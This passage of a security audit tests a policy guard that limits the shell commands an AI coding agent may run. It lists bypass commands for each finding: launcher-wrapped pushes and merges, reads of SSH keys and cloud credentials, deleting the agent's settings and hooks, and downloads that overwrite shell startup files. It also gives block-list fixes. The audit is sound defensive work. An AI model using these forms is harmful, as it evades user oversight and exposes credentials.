**Fix.** Do not assume the target. For an implicit, HEAD or @ target, allow only when no earlier command in the same script can change HEAD, upstream or push config, and have the caller pass the resolved current branch; otherwise deny.

Sketch for `packages/policy/src/rules.ts`:

```ts
// checkGit receives `changedState` = true when an earlier command in this script was
// git checkout/switch/branch -u|--set-upstream-to/config/update-ref/symbolic-ref or used -c remote.*|push.*|branch.*
const implicit = (d: string) => d === 'HEAD' || d === '@' || d === '';
if (
  (!refspecs.length ||
    refspecs.some((s) => implicit((s.includes(':') ? s.split(':').pop()! : s).replace(/^\+/, '')))) &&
  changedState
)
  return deny(
    'protected-push',
    'Name the branch to push (git push origin <branch>) after switching branches or changing push settings.',
  );
// line 142: const target = implicit(dst) ? ctx.branch : dst;  (also map '@')
```

## Merge detection for APIs and GraphQL matches argv substrings, not the request

- **Fingerprint:** `policy/rules/merge-detection-argv-substring`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Guard decisions reproduced; API names (enqueuePullRequest, GitLab merge endpoint, gh -F @file) are documented behaviour.

The merge rule for `gh api` and HTTP clients looks for URL and mutation names in the literal argv. A GraphQL body read from a file (`-F query=@q.gql`, `curl -d @body.json`), the merge-queue mutation enqueuePullRequest, an upper-case host, GitLab's merge_requests/<iid>/merge endpoint, curl URL globbing and any HTTP client outside curl/wget/http/xh (node -e fetch) all pass. Merged: policy/rules/http-merge-url-match.

**Root cause.** rules.ts:162-169 and 174-181 run case-sensitive regexes over joined argv (api.github.com, /pulls/\d+/merge, three GitHub mutation names) and checkHttp is only reached for four client names (253); request bodies in files and other clients are invisible.

**Intended behavior.** Plan s-policy row 'Merging, marking ready: every code host CLI, API and GraphQL form'.

**Trace**

| Step        | Location                           | Scope        | What happens                                                                                               |
| ----------- | ---------------------------------- | ------------ | ---------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash    | Agent-supplied bash script enters the guard; parseBash returns simple commands with literal name and args. |
| propagation | `packages/policy/src/rules.ts:164` | checkHostCli | gh api: URL/mutation substring match; -F with @file hides the body.                                        |
| propagation | `packages/policy/src/rules.ts:177` | checkHttp    | Case-sensitive GitHub URL and /pulls/\d+/merge only; no GitLab merge_requests path.                        |
| sink        | `packages/policy/src/rules.ts:253` | checkBash    | Only curl/wget/http/xh reach checkHttp; node, python and others fall to ALLOW at 258.                      |

**Evidence**

- `packages/policy/src/rules.ts:165`: Mutation list lacks enqueuePullRequest.
- `packages/policy/src/rules.ts:168`: -f/-F fallback needs 'ready|merge' in argv text.
- `packages/policy/src/rules.ts:177`: Case-sensitive URL regex, GitHub pulls path only.
- `packages/policy/src/rules.ts:253`: Fixed list of four HTTP clients.

**Conditions**

- authentication_level: The command is issued by an AI agent running in a space (lower trust than the user), for example after reading attacker-written repository or ticket content.
- system_configuration: The guard is a library contract today; it is not wired into an agent PreToolUse hook until plan step D7.2, so no live agent is affected yet.
- data_state: Body-from-file forms need the agent to write the request file first, which the write rules allow inside the space or temp folders.

**Principal.** An AI agent in a space trying to merge or enqueue a PR through the code host API.

**Inputs (dummy data only)**

- `gh api graphql -F query=@q.gql`
- `gh api graphql -f query='mutation{enqueuePullRequest(input:{pullRequestId:"x"}){clientMutationId}}'`
- `curl https://api.github.com/graphql -d @body.json`
- `curl -X PUT https://API.GITHUB.COM/repos/o/r/pulls/1/merge`
- `curl -X PUT https://gitlab.com/api/v4/projects/1/merge_requests/4/merge`
- `node -e "fetch('https://api.github.com/repos/o/r/pulls/1/merge',{method:'PUT'})"`

**Reproduction**

1. Dummy context {mode:'space', spaceRoot:'/w/space', branch:'feat-x', struktHome:'/h/strukt', checksPassed:true, home:'/Users/me'}.
2. Re-run: in the audit sandbox, `await initBash()` then call checkBash(payload, ctx) from packages/policy/src/index.ts for each payload; observed decisions are in agents/v-policy-git/artifacts/results.json.
3. gh api --help (gh 2.102.0) documents that -F values starting with @ are read from a file.

**Observed result.** All payloads returned ALLOW while `curl -X PUT https://api.github.com/repos/o/r/pulls/1/merge` returned DENY merge. No request was sent (no network); effects rest on documented API and tool behaviour.

**Impact.** Lets an agent merge or enqueue a PR, which the plan reserves for the user; not executed against a host, and host-side rules may still apply.

**Likelihood.** Not wired to any agent hook yet (D7.2); once wired, an agent must choose or be steered to the alternate form, which is cheap and well known.

**Fix.** A substring denylist cannot cover request bodies or arbitrary clients. Minimal fix: lower-case before matching, add GitLab and merge-queue patterns, refuse GraphQL/API bodies read from files or stdin, and refuse non-GET requests to code-host API hosts from any program not routed through Strukt's own tools.

Sketch for `packages/policy/src/rules.ts`:

```ts
const HOST_API = /(api\.github\.com|\/api\/v[34]\/|\/api\/graphql|\/graphql\b)/i;
const MERGE_TEXT =
  /\/(pulls|merge_requests)\/\d+\/merge|mergePullRequest|enqueuePullRequest|markPullRequestReadyForReview|enablePullRequestAutoMerge/i;
function refersToMerge(joined: string) {
  return (
    MERGE_TEXT.test(joined) ||
    (HOST_API.test(joined) && /(^| )(-d|--data[^ ]*|-F|--field|-f|--input|-T)[ =]?@/.test(joined))
  );
}
// use refersToMerge in checkHostCli (api) and checkHttp; additionally, in checkBash, for any command whose joined
// argv matches HOST_API and that is not a known read-only client invocation, deny('merge', 'Code host API writes go through Strukt.')
```

## Command launchers hide git, host CLIs and HTTP clients from every rule

- **Fingerprint:** `policy/rules/name-dispatch-ignores-command-wrappers`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Guard decisions reproduced in the sandbox for every payload; launcher semantics are standard shell behaviour and need no environment fact.

checkBash picks rules by the basename of the simple command's name. When git, gh/glab or curl is started through a launcher (env, command, exec, nohup, timeout, xargs, find -exec), the name is the launcher, so the protected-push, force-push, rename, merge and push-before-checks rules never run.

**Root cause.** rules.ts:207 derives `name` from cmd.name only and dispatches git (235), host CLI (249) and HTTP (253) checks on it; nothing unwraps launcher builtins/utilities whose arguments are the real program and its argv.

**Intended behavior.** Plan s-policy (Refused table): pushing to protected branches, force pushes to shared branches, renaming the branch and merging are refused in every form an agent can run.

**Trace**

| Step        | Location                           | Scope     | What happens                                                                                               |
| ----------- | ---------------------------------- | --------- | ---------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash | Agent-supplied bash script enters the guard; parseBash returns simple commands with literal name and args. |
| propagation | `packages/policy/src/rules.ts:207` | checkBash | name = basename(cmd.name), e.g. 'env' or 'xargs' for `env git push origin main`.                           |
| sink        | `packages/policy/src/rules.ts:235` | checkBash | git/host-CLI/HTTP checks (235, 249, 253) are skipped; loop ends in ALLOW at 258.                           |

**Evidence**

- `packages/policy/src/rules.ts:207`: Dispatch uses only path.basename(cmd.name).
- `packages/policy/src/rules.ts:258`: Default decision is ALLOW when no rule matched.
- `packages/policy/src/bash.ts:89`: Parser already special-cases `env` for unsets, but leaves name='env' and the wrapped program in args.
- `docs/plan/strukt-build-plan.html:554`: Plan row: pushing to protected branches, including force pushes to shared branches, is refused.

**Conditions**

- authentication_level: The command is issued by an AI agent running in a space (lower trust than the user), for example after reading attacker-written repository or ticket content.
- system_configuration: The guard is a library contract today; it is not wired into an agent PreToolUse hook until plan step D7.2, so no live agent is affected yet.

**Principal.** An AI agent in a space whose commands pass through checkBash, trying to (or induced to) push to a protected branch, force-push a shared branch, rename the branch or merge a PR, which the policy reserves for the user.

**Inputs (dummy data only)**

- `env git push origin main`
- `command git push origin main`
- `exec git push origin main`
- `timeout 60 git push origin main`
- `echo main | xargs git push origin`
- `find . -maxdepth 0 -exec git push origin main \;`
- `env gh pr merge 1`
- `env curl -X PUT https://api.github.com/repos/o/r/pulls/1/merge`
- `env git branch -m y`
- `env rm -rf /Users/me/proj`
- `command rm -rf /Users/me/proj`
- `sudo rm -rf /Users/me/proj`
- `nohup rm -rf /Users/me/proj`
- `xargs rm -rf <<< /Users/me/proj`
- `find /Users/me -name x -exec rm {} +`

**Reproduction**

1. Dummy context {mode:'space', spaceRoot:'/w/space', branch:'feat-x', struktHome:'/h/strukt', checksPassed:true, home:'/Users/me'}.
2. Re-run: in the audit sandbox, `await initBash()` then call checkBash(payload, ctx) from packages/policy/src/index.ts for each payload; observed decisions are in agents/v-policy-git/artifacts/results.json.
3. Controls in the same run: `git push origin main` -> DENY protected-push, `gh pr merge 1` -> DENY merge, `git branch -m y` -> DENY rename-branch.
4. Same root cause for file writes (merged from policy/rules/wrapper-commands-not-unwrapped): the six rm payloads were re-run by an independent verifier; decisions in agents/v-policy-fs/artifacts/results.json (group c2_wrappers); control `rm -rf /Users/me/proj` -> DENY writes-outside.

**Observed result.** Every wrapped payload returned ALLOW while the unwrapped controls returned DENY (protected-push, merge, rename-branch). Each launcher runs its operand as the program with the remaining argv (standard POSIX/bash semantics), so the guarded action would run. The same holds for file-writing commands: wrapped `rm -rf /Users/me/proj` forms returned ALLOW while the plain form returned DENY writes-outside.

**Impact.** Fully defeats the push/merge/rename rules for any command by prefixing a launcher; consequences are a push to main, a force push over a teammate's branch or a merged PR, limited to repos the user's credentials reach and to whatever host-side branch protection does not stop.

**Likelihood.** Not wired to any agent hook yet (D7.2); once wired, an agent must choose or be steered to the alternate form, which is cheap and well known.

**Fix.** Before dispatch, unwrap known launchers to the real program and argv and run the same checks on it; fail closed when the wrapped argv cannot be fully known (xargs/find -exec append or substitute arguments).

Sketch for `packages/policy/src/rules.ts`:

```ts
const LAUNCHERS: Record<string, (a: (string | undefined)[]) => number> = {
  env: (a) => a.findIndex((x) => x === undefined || (!x.startsWith('-') && !x.includes('='))),
  command: (a) => a.findIndex((x) => x === undefined || !x.startsWith('-')),
  exec: (a) => a.findIndex((x) => x === undefined || !x.startsWith('-')),
  nohup: () => 0,
  time: () => 0,
  sudo: (a) => a.findIndex((x) => x === undefined || !x.startsWith('-')),
  nice: (a) => a.findIndex((x) => x === undefined || !x.startsWith('-')),
  timeout: (a) => a.findIndex((x) => x === undefined || !x.startsWith('-')) + 1,
};
const GUARDED = (n: string) => n === 'git' || HOST_CLIS.has(n) || ['curl', 'wget', 'http', 'xh'].includes(n);
// in checkBash, replace line 207:
let name = cmd.name ? path.basename(cmd.name) : undefined;
let args = cmd.args;
while (name && LAUNCHERS[name]) {
  const i = LAUNCHERS[name]!(args);
  if (i < 0 || i >= args.length) break;
  if (args[i] === undefined) return deny('obfuscation', 'A program started at runtime can’t be checked.');
  name = path.basename(args[i]!);
  args = args.slice(i + 1);
}
if ((name === 'xargs' || name === 'find') && args.some((a) => a !== undefined && GUARDED(path.basename(a))))
  return deny(
    'obfuscation',
    'git, code-host CLIs and HTTP clients can’t be started through xargs or find -exec.',
  );
const c = { ...cmd, name, args }; // use `c` for the git, host-CLI and HTTP checks below
```

## Ref updates by commands other than `git push` are not checked

- **Fingerprint:** `policy/rules/push-plumbing-subcommands-unchecked`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** medium. send-pack effect reproduced; subtree and REST forms are documented behaviour not executed offline.

The protected-push rule only parses `git push`. `git send-pack <url> feat-x:refs/heads/main`, `git subtree push ... origin main` and a REST ref update through `gh api -X PATCH repos/o/r/git/refs/heads/main` update protected remote branches with no check.

**Root cause.** checkGit acts only when sub === 'push' (rules.ts:122), and checkHostCli (157-172) only looks for merge/ready words, so other ways to write a remote ref are allowed by default.

**Intended behavior.** Plan s-policy: pushing to protected branches is refused, including refspec tricks.

**Trace**

| Step        | Location                           | Scope        | What happens                                                                                               |
| ----------- | ---------------------------------- | ------------ | ---------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash    | Agent-supplied bash script enters the guard; parseBash returns simple commands with literal name and args. |
| propagation | `packages/policy/src/rules.ts:122` | checkGit     | Only 'push' is checked; send-pack/subtree/http-push fall through.                                          |
| propagation | `packages/policy/src/rules.ts:162` | checkHostCli | gh api calls checked only for merge/ready patterns.                                                        |
| sink        | `packages/policy/src/rules.ts:258` | checkBash    | ALLOW.                                                                                                     |

**Evidence**

- `packages/policy/src/rules.ts:122`: Push rule keyed on sub === 'push'.
- `packages/policy/src/rules.ts:164`: api check matches merge/ready only.

**Conditions**

- authentication_level: The command is issued by an AI agent running in a space (lower trust than the user), for example after reading attacker-written repository or ticket content.
- system_configuration: The guard is a library contract today; it is not wired into an agent PreToolUse hook until plan step D7.2, so no live agent is affected yet.
- third_party_dependency: gh api ref updates go to the code host; host-side branch protection, if configured, may still refuse them.

**Principal.** An AI agent in a space whose commands pass through checkBash, trying to (or induced to) push to a protected branch, force-push a shared branch, rename the branch or merge a PR, which the policy reserves for the user.

**Inputs (dummy data only)**

- `git send-pack git@github.com:o/r.git feat-x:refs/heads/main`
- `git subtree push --prefix=lib origin main`
- `gh api -X PATCH repos/o/r/git/refs/heads/main -f sha=0123abc -F force=true`

**Reproduction**

1. Dummy context {mode:'space', spaceRoot:'/w/space', branch:'feat-x', struktHome:'/h/strukt', checksPassed:true, home:'/Users/me'}.
2. Re-run: in the audit sandbox, `await initBash()` then call checkBash(payload, ctx) from packages/policy/src/index.ts for each payload; observed decisions are in agents/v-policy-git/artifacts/results.json.
3. Real git 2.50.1 behaviour was checked offline against a local bare remote fixture; per-command remote ref changes are in agents/v-policy-git/artifacts/gitsem.out. The fixture ran send-pack against the local bare remote path.

**Observed result.** All three returned ALLOW. In the fixture `git send-pack <remote> feat-x:refs/heads/main` advanced the remote's main. git subtree push and the GitHub 'update a reference' REST call were not executed (subtree needs a prefix fixture; the REST call needs the network) and rest on documented behaviour.

**Impact.** send-pack update of main demonstrated locally; it bypasses the rule completely, but these commands are less common and the API path may meet host-side protection.

**Likelihood.** Not wired to any agent hook yet (D7.2); once wired, an agent must choose or be steered to the alternate form, which is cheap and well known.

**Fix.** Treat send-pack, http-push and `subtree push` like push (or refuse them), and refuse code-host API writes to git refs.

Sketch for `packages/policy/src/rules.ts`:

```ts
// checkGit
if (sub === 'send-pack' || sub === 'http-push' || (sub === 'subtree' && words[0] === 'push'))
  return deny('protected-push', `git ${sub} isn’t allowed; use git push.`);
// checkHostCli, inside words[0] === 'api'
if (
  /\/git\/refs\b/.test(joined) &&
  (/(^| )(-X|--method) *(PATCH|POST|PUT|DELETE)/i.test(joined) ||
    words.some((w) => /^-[fF]$|^--(raw-)?field$/.test(w)))
)
  return deny('protected-push', 'Changing branches through the code host API isn’t allowed.');
```

## Secret-path rule matches only literal argument strings, missing input redirects, variables, directory forms, globs and cd

- **Fingerprint:** `policy/rules/secret-path-lexical-argv-match`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Every form reproduced against a paired deny control; the shell semantics are standard.

SECRET_PATHS is tested only against args that are fully literal. `cat $HOME/.ssh/id_rsa` (arg is runtime-built, so skipped), `cat < ~/.ssh/id_rsa` (input redirects are never collected), `tar -cf /tmp/k.tar ~/.ssh` (the .ssh regex needs a trailing slash), `cd ~/.ssh && cat id_rsa`, and glob forms such as `cat ~/.ss?/id_rsa` or `cat ~/.aws/credential*` are all allowed while `cat ~/.ssh/id_rsa` is denied.

**Root cause.** rules.ts:232 applies the regexes to `a && ...` literal args only (undefined args pass), ignores `<` redirects (bash.ts collectRedirect drops them), uses `\.ssh\/` that requires a trailing slash, and does not track cwd or globbing.

**Intended behavior.** Plan s-policy refuses reading SSH keys and cloud credentials in any form.

**Trace**

| Step        | Location                           | Scope           | What happens                                                                                                                                  |
| ----------- | ---------------------------------- | --------------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash       | Library entry that decides whether an AI agent may run a bash script; the planned PreToolUse hook (D7.2) will call it with agent-chosen text. |
| propagation | `packages/policy/src/bash.ts:130`  | collectRedirect | Redirects without `>` return early, so `< ~/.ssh/id_rsa` is never recorded.                                                                   |
| propagation | `packages/policy/src/rules.ts:80`  | SECRET_PATHS    | /(^\|\/)\.ssh\// requires a slash after .ssh, so the directory itself does not match.                                                         |
| sink        | `packages/policy/src/rules.ts:232` | checkBash       | Only defined literal args are tested; `$HOME/...` is undefined and skipped.                                                                   |

**Evidence**

- `packages/policy/src/rules.ts:232`: cmd.args.some((a) => a && SECRET_PATHS.some(...)).
- `packages/policy/src/rules.ts:80`: Trailing-slash requirement.
- `packages/policy/src/bash.ts:130`: if (!op.includes('>')) return;
- `docs/plan/strukt-build-plan.html:560`: Refused: SSH keys, cloud credentials.

**Conditions**

- authorization_role: The script is chosen by an AI agent running in a space (lower trust than the user, possibly steered by prompt injection from repo or ticket content).
- system_configuration: The guard is not yet wired into an agent hook (plan D7.2); today the effect is a wrong allow decision from the library contract that the hook will rely on.

**Principal.** An agent wants the user private SSH key or cloud credentials, which `cat ~/.ssh/id_rsa` is refused for.

**Inputs (dummy data only)**

- `cat $HOME/.ssh/id_rsa`
- `cat < ~/.ssh/id_rsa`
- `tar -cf /tmp/k.tar ~/.ssh`
- `cd ~/.ssh && cat id_rsa`
- `cat ~/.ss?/id_rsa`
- `cat ~/.aws/credential*`
- `cat ~/.ssh/id_rsa`

**Reproduction**

1. Run agents/v-policy-fs/artifacts/harness.mts with the target's tsx loader inside the audit sandbox; it calls await initBash() and then checkBash(script, ctx) with ctx { mode: 'space', spaceRoot: '/w/space', branch: 'feat-x', struktHome: '/h/strukt', checksPassed: true, home: '/Users/me' } (mode varied where stated). Nothing is executed as bash.
2. See group c5_secrets against the control `cat ~/.ssh/id_rsa`; parse dump `redirect_in` shows cat with no args and no writes.
3. Recorded output: agents/v-policy-fs/artifacts/results.json.

**Observed result.** All six bypass forms -> allow; control -> deny (secrets). In bash each form reads the same key or credential file.

**Impact.** Disclosure of the user private SSH key or cloud credentials to the agent and whatever it sends output to.

**Likelihood.** Not reachable by a live agent until the D7.2 hook lands; once wired, the bypass is a one-line command any agent could produce, including unintentionally.

**Fix.** Deny when any arg is runtime-built and the command is not trivially safe, collect input redirects as reads, match `.ssh` with or without a trailing component, treat glob words as unverifiable, and resolve relative args against a tracked cwd (see the write-path finding).

Sketch for `packages/policy/src/rules.ts`:

```ts
const SECRET_PATHS = [
  /(^|\/)\.ssh(\/|$)/,
  /(^|\/)\.aws(\/|$)/,
  /(^|\/)\.config\/gcloud(\/|$)/,
  /(^|\/)\.netrc$/,
  /(^|\/)\.docker\/config\.json$/,
  /Library\/Keychains(\/|$)/,
];
// in checkBash: check [...cmd.args, ...cmd.reads] and treat undefined or glob args as a deny when they could name a secret path
if (
  [...cmd.args, ...cmd.reads].some((a) =>
    a === undefined
      ? /\$(HOME|\{HOME\})|~/.test(cmd.text)
      : SECRET_PATHS.some((re) => re.test(expandHome(a, ctx))),
  )
)
  return deny('secrets', 'SSH keys and cloud credentials are off limits.');
```

Sketch for `packages/policy/src/bash.ts`:

```ts
// collectRedirect: record `<` destinations in a new SimpleCommand.reads array instead of returning early
if (!op.includes('>')) {
  if (op === '<') reads.push(literal(node.childForFieldName('destination')));
  return;
}
```

## Agent-settings tampering rule misses the .claude folder itself, the hooks folder, .strukt, and case variants

- **Fingerprint:** `policy/rules/tampering-descendant-only-match`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Reproduced with paired deny controls; case-insensitive APFS is the macOS default, which is stated as a condition.

writableTarget denies only when the path relative to the space matches `^\.claude\/(settings[^/]*\.json|hooks\/)` or `^\.strukt\/rules`. Deleting or replacing an ancestor is allowed (`rm -rf .claude`, `rm -rf .claude/hooks`, `rm -rf .strukt`), and on the default case-insensitive APFS volume `echo {} > .Claude/Settings.json` or `.CLAUDE/settings.json` overwrites the managed settings while passing the case-sensitive regex. Globs (`rm .claude/setting?.json`) also pass.

**Root cause.** The regex at rules.ts:69 matches only descendants with exact lowercase spelling; it neither treats a target that contains the protected paths (an ancestor) as tampering nor compares case-insensitively.

**Intended behavior.** Plan s-policy Tampering: agent settings and hooks, Strukt state and rules can not be changed by the agent, by any path that reaches them.

**Trace**

| Step        | Location                           | Scope          | What happens                                                                                                                                  |
| ----------- | ---------------------------------- | -------------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash      | Library entry that decides whether an AI agent may run a bash script; the planned PreToolUse hook (D7.2) will call it with agent-chosen text. |
| propagation | `packages/policy/src/rules.ts:67`  | writableTarget | rel computed lexically from spaceRoot.                                                                                                        |
| sink        | `packages/policy/src/rules.ts:69`  | writableTarget | `.claude`, `.claude/hooks` and `.Claude/Settings.json` fail the regex, so line 71 returns ALLOW.                                              |

**Evidence**

- `packages/policy/src/rules.ts:69`: /^\.claude\/(settings[^/]*\.json|hooks\/)/.test(rel) || /^\.strukt\/rules/.test(rel)
- `docs/plan/strukt-build-plan.html:559`: Refused: agent settings and hooks, strukt state and rules.

**Conditions**

- authorization_role: The script is chosen by an AI agent running in a space (lower trust than the user, possibly steered by prompt injection from repo or ticket content).
- system_configuration: The guard is not yet wired into an agent hook (plan D7.2); today the effect is a wrong allow decision from the library contract that the hook will rely on.
- environmental_dependency: Case variants need a case-insensitive volume (the macOS default); ancestor deletion works on any volume.

**Principal.** An agent removes or replaces the space agent settings or hooks that Strukt manages, for example to drop a guard hook or install permissive settings.

**Inputs (dummy data only)**

- `rm -rf .claude/hooks`
- `rm -rf .claude`
- `rm -rf .strukt`
- `echo {} > .Claude/Settings.json`
- `echo {} > .CLAUDE/settings.json`
- `rm .claude/setting?.json`
- `echo x > .claude/settings.json`
- `rm -rf .claude/hooks/a.sh`

**Reproduction**

1. Run agents/v-policy-fs/artifacts/harness.mts with the target's tsx loader inside the audit sandbox; it calls await initBash() and then checkBash(script, ctx) with ctx { mode: 'space', spaceRoot: '/w/space', branch: 'feat-x', struktHome: '/h/strukt', checksPassed: true, home: '/Users/me' } (mode varied where stated). Nothing is executed as bash.
2. See group c4_tampering against controls `echo x > .claude/settings.json` and `rm -rf .claude/hooks/a.sh`. The hunter payload `cp -r evil /w/space/.claude` was not kept: it only reaches settings when the copied tree contains settings files and .claude is absent, so it adds nothing beyond `rm -rf .claude`.
3. Recorded output: agents/v-policy-fs/artifacts/results.json.

**Observed result.** All six bypass forms -> allow; both controls -> deny (tampering).

**Impact.** Removing or replacing managed agent settings and hooks can disable the guard layer for later turns, but the effect is confined to that space.

**Likelihood.** Not reachable by a live agent until the D7.2 hook lands; once wired, the bypass is a one-line command any agent could produce, including unintentionally.

**Fix.** Compare case-insensitively and deny a target that is a protected path, inside it, or an ancestor of it; treat glob words as unverifiable.

Sketch for `packages/policy/src/rules.ts`:

```ts
const PROTECTED_IN_SPACE = [
  '.claude/settings.json',
  '.claude/settings.local.json',
  '.claude/hooks',
  '.strukt/rules',
];
// in writableTarget, inside the space:
const r = rel.toLowerCase();
if (
  PROTECTED_IN_SPACE.some((p) => r === p || r.startsWith(p + '/') || p.startsWith(r + '/')) ||
  /^\.claude\/settings[^/]*\.json$/.test(r)
)
  return deny('tampering', 'Agent settings and hooks are managed by Strukt.');
```

## Glob refspecs push every branch, including protected ones

- **Fingerprint:** `policy/rules/wildcard-refspec-unchecked`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Guard decisions and real git effects reproduced locally.

A refspec such as 'refs/heads/_:refs/heads/_' pushes all local branches, including main, and with --prune deletes remote branches with no local counterpart. The guard checks the literal destination '*' against protected names, finds no match and allows it.

**Root cause.** rules.ts:134-136 takes the literal destination text and passes it to isProtected; glob refspecs are never expanded or refused.

**Intended behavior.** Plan s-policy: pushes to protected branches, including refspec tricks, and pushing every branch are refused.

**Trace**

| Step        | Location                           | Scope     | What happens                                                                                               |
| ----------- | ---------------------------------- | --------- | ---------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash | Agent-supplied bash script enters the guard; parseBash returns simple commands with literal name and args. |
| propagation | `packages/policy/src/rules.ts:134` | checkGit  | dst = 'refs/heads/*'.                                                                                      |
| sink        | `packages/policy/src/rules.ts:136` | checkGit  | isProtected('refs/heads/*') is false; push allowed.                                                        |

**Evidence**

- `packages/policy/src/rules.ts:134`: Destination taken literally.
- `packages/policy/src/rules.ts:36`: isProtected strips refs/heads/ and compares names; '*' matches nothing.
- `packages/policy/src/rules.ts:125`: --all/--mirror are refused, but the equivalent glob refspec is not.

**Conditions**

- authentication_level: The command is issued by an AI agent running in a space (lower trust than the user), for example after reading attacker-written repository or ticket content.
- system_configuration: The guard is a library contract today; it is not wired into an agent PreToolUse hook until plan step D7.2, so no live agent is affected yet.

**Principal.** An AI agent in a space whose commands pass through checkBash, trying to (or induced to) push to a protected branch, force-push a shared branch, rename the branch or merge a PR, which the policy reserves for the user.

**Inputs (dummy data only)**

- `git push origin 'refs/heads/*:refs/heads/*'`
- `git push --prune origin 'refs/heads/*:refs/heads/*'`

**Reproduction**

1. Dummy context {mode:'space', spaceRoot:'/w/space', branch:'feat-x', struktHome:'/h/strukt', checksPassed:true, home:'/Users/me'}.
2. Re-run: in the audit sandbox, `await initBash()` then call checkBash(payload, ctx) from packages/policy/src/index.ts for each payload; observed decisions are in agents/v-policy-git/artifacts/results.json.
3. Real git 2.50.1 behaviour was checked offline against a local bare remote fixture; per-command remote ref changes are in agents/v-policy-git/artifacts/gitsem.out.

**Observed result.** Both returned ALLOW. With real git both pushed every local branch and advanced the remote's main (the non-fast-forward 'other' was rejected, so git exited 1 after updating the rest).

**Impact.** Equivalent to the refused --all push; updates protected branches in one command, demonstrated against a local remote.

**Likelihood.** Not wired to any agent hook yet (D7.2); once wired, an agent must choose or be steered to the alternate form, which is cheap and well known.

**Fix.** Refuse any refspec containing '*' (git's only glob character in refspecs).

Sketch for `packages/policy/src/rules.ts`:

```ts
// in the loop at line 133
if (spec.includes('*'))
  return deny('protected-push', 'Pushing with a wildcard refspec isn’t allowed; name the branch.');
```

## Writes are detected only for 11 named commands, sed -i and `>` redirects; other writers pass unchecked

- **Fingerprint:** `policy/rules/write-detection-command-denylist`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Reproduced with paired deny controls; macOS-native payloads (dd, curl -o, tar -C, sed -I, install, rsync) are real, and GNU-only spellings are flagged as such.

Write targets come from output redirects, the WRITE_COMMANDS map (rm, rmdir, mv, cp, touch, mkdir, tee, ln, chmod, chown, truncate) and `sed -i`. Every other file-writing command is allowed with any destination: `dd of=`, `curl -o`, `wget -O` (including into Strukt state), `install`, `tar -C`, `rsync`, `sort -o`, `find -delete`, sed `w` commands, BSD `sed -I`, `defaults write`, `crontab`, and interpreter one-liners such as `python3 -c` and `node -e`. Destination flags of listed commands are also dropped (GNU `cp -t`, `--target-directory=`, `sed --in-place`), though those spellings are GNU-only and fail with the stock macOS tools.

**Root cause.** Write detection in checkBash is a denylist of command names with per-command positional heuristics (rules.ts:88-100, 211-217); commands not in the map contribute no targets, and flags carrying a destination are filtered out with every other `-` argument.

**Intended behavior.** Plan s-policy refuses writes outside the space (except temp, reference copies) and tampering with Strukt state; this must hold whichever command performs the write.

**Trace**

| Step        | Location                           | Scope          | What happens                                                                                                                                  |
| ----------- | ---------------------------------- | -------------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash      | Library entry that decides whether an AI agent may run a bash script; the planned PreToolUse hook (D7.2) will call it with agent-chosen text. |
| propagation | `packages/policy/src/rules.ts:88`  | WRITE_COMMANDS | Fixed map of 11 commands; each extractor drops all args starting with `-`.                                                                    |
| propagation | `packages/policy/src/rules.ts:211` | checkBash      | Targets are added only when basename(name) is in the map; sed handled separately for `-i` only.                                               |
| sink        | `packages/policy/src/rules.ts:218` | checkBash      | With no targets, the write check loop is empty and the command is allowed.                                                                    |

**Evidence**

- `packages/policy/src/rules.ts:88`: WRITE_COMMANDS map.
- `packages/policy/src/rules.ts:216`: sed in-place detection only for '-i' / '-i*'.
- `docs/plan/strukt-build-plan.html:558`: Refused: writes outside the space.

**Conditions**

- authorization_role: The script is chosen by an AI agent running in a space (lower trust than the user, possibly steered by prompt injection from repo or ticket content).
- system_configuration: The guard is not yet wired into an agent hook (plan D7.2); today the effect is a wrong allow decision from the library contract that the hook will rely on.

**Principal.** An agent writes or deletes files outside the space, or overwrites Strukt state, using a writer the guard does not know.

**Inputs (dummy data only)**

- `dd if=evil of=/Users/me/.zshrc`
- `curl -o /Users/me/.zshrc https://example.invalid/x`
- `wget -O /h/strukt/strukt.db https://example.invalid/x`
- `install -m 755 evil /Users/me/bin/git`
- `tar -xf a.tar -C /Users/me`
- `rsync -a evil/ /Users/me/`
- `sed -I "" s/a/b/ /Users/me/.zshrc`
- `sed 's/a/a/w /Users/me/.zshrc' f`
- `sort -o /Users/me/.zshrc a`
- `find /Users/me/proj -delete`
- `python3 -c "import shutil;shutil.rmtree('/Users/me/proj')"`
- `node -e "require('fs').writeFileSync('/h/strukt/rules.json','{}')"`
- `cp -t /Users/me/x a.txt`
- `echo x > /Users/me/.zshrc`
- `rm -rf /Users/me/proj`

**Reproduction**

1. Run agents/v-policy-fs/artifacts/harness.mts with the target's tsx loader inside the audit sandbox; it calls await initBash() and then checkBash(script, ctx) with ctx { mode: 'space', spaceRoot: '/w/space', branch: 'feat-x', struktHome: '/h/strukt', checksPassed: true, home: '/Users/me' } (mode varied where stated). Nothing is executed as bash.
2. See group c1_write_denylist against controls `echo x > /Users/me/.zshrc` and `rm -rf /Users/me/proj`. No network request is made; the curl/wget URLs are never fetched.
3. Recorded output: agents/v-policy-fs/artifacts/results.json.

**Observed result.** All 17 payloads in c1_write_denylist -> allow (including writes into /h/strukt, the Strukt state folder); both controls -> deny (writes-outside).

**Impact.** Arbitrary writes and deletions outside the worktree, including the Strukt state folder (database, rules) and shell startup files, limited to what the user uid can already write.

**Likelihood.** Not reachable by a live agent until the D7.2 hook lands; once wired, the bypass is a one-line command any agent could produce, including unintentionally.

